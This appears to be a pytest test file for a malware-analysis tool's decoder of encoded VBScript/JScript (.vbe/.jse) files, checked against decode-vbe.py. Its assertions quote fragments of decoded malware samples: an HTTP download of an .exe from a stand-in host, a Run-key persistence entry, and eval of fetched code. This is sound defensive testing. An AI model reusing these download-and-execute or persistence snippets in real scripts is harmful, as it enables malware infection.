"""Own Script Encoder decoder (parsers/script_encoder.py), decode-vbe.py's replacement."""

from __future__ import annotations

import random
import subprocess
import sys
from pathlib import Path

import pytest

from docutracex.parsers import javascript
from docutracex.parsers import script_encoder as se

ROOT = Path(__file__).resolve().parent.parent
VBE = ROOT / "samples" / "vbscript" / "sample_encoded_dropper.vbe"
JSE = ROOT / "samples" / "javascript" / "sample_encoded_loader.jse"


def test_round_trip_with_escapes_and_non_ascii() -> None:
    plain = 'If a <> b Then MsgBox "@ <x>"\r\n\tWScript.Echo "año 2026-0187"\x01\r\n'
    enc = se.encode(plain)
    assert enc.startswith("#@~^") and enc.endswith("==^#~@")
    assert "@!" in enc and "@*" in enc and "@$" in enc and "@#@&" in enc and "ñ" in enc
    (b,) = se.decode_blocks(enc)
    assert b["code"] == plain and b["length_ok"] and b["checksum_ok"]


def test_every_block_of_a_page_and_text_around() -> None:
    page = ("<html><script language=\"VBScript.Encode\">" + se.encode("MsgBox 1") + "</script>"
            "<script language=\"JScript.Encode\">" + se.encode("var u = 'http://cdn-update.example.net/a';")
            + "</script></html>")
    blocks = se.decode_blocks(page)
    assert [b["code"] for b in blocks] == ["MsgBox 1", "var u = 'http://cdn-update.example.net/a';"]
    assert se.decode("no marker here") == ""


def test_samples_decode() -> None:
    vbe = se.decode(VBE.read_bytes().decode("latin-1"))
    assert 'x.Open "GET", "http://cdn-update.example.net/files/factura_2026-0187.exe", False' in vbe
    assert "CurrentVersion\\Run\\FacturaSync" in vbe
    jse = se.decode(JSE.read_bytes().decode("latin-1"))
    assert "https://billing-portal.example/f/2026-0187.js" in jse and "203.0.113.47" in jse


def test_damaged_input_never_raises() -> None:
    enc = VBE.read_bytes().decode("latin-1")
    rnd = random.Random(187)
    for _ in range(200):
        s = list(enc)
        for _k in range(rnd.randint(1, 10)):
            s[rnd.randrange(len(s))] = chr(rnd.randrange(256))
        for b in se.decode_blocks("".join(s)):
            assert isinstance(b["code"], str)
    assert se.decode_blocks("#@~^!!!!!!==abc######==^#~@") == []


def test_matches_didier_decode_vbe() -> None:
    from docutracex.parsers.didier import didier_dir
    script = didier_dir() / "decode-vbe.py"
    if not script.is_file():
        pytest.skip("decode-vbe.py not provisioned")
    for p in (VBE, JSE):
        text = p.read_bytes().decode("latin-1")
        out = subprocess.run([sys.executable, str(script)], input=text, capture_output=True, text=True,
                             encoding="latin-1", check=False).stdout
        c = se.compare(out, se.decode(text))
        assert c["both"] and not c["only_decode-vbe"] and not c["only_docutracex"], c


def test_engines_use_the_own_decoder_and_compare(monkeypatch) -> None:
    got = javascript.decode_encoded(VBE)
    assert "MSXML2.XMLHTTP" in got["code"] and got["checksum_ok"] is True
    monkeypatch.setattr(javascript, "_decode_vbe_tool", lambda _p, _t: "Set sh = CreateObject(\"WScript.Shell\")\nonly-in-tool")
    got = javascript.decode_encoded(VBE)
    assert got["compare"]["only_decode-vbe"] == ["only-in-tool"]
    assert 'Set sh = CreateObject("WScript.Shell")' in got["compare"]["both"]
    monkeypatch.setattr(javascript, "_decode_vbe_tool", lambda _p, _t: "")
    assert javascript.decode_encoded(JSE)["compare"] is None and "eval(x.responseText)" in javascript._decode_jse(JSE)
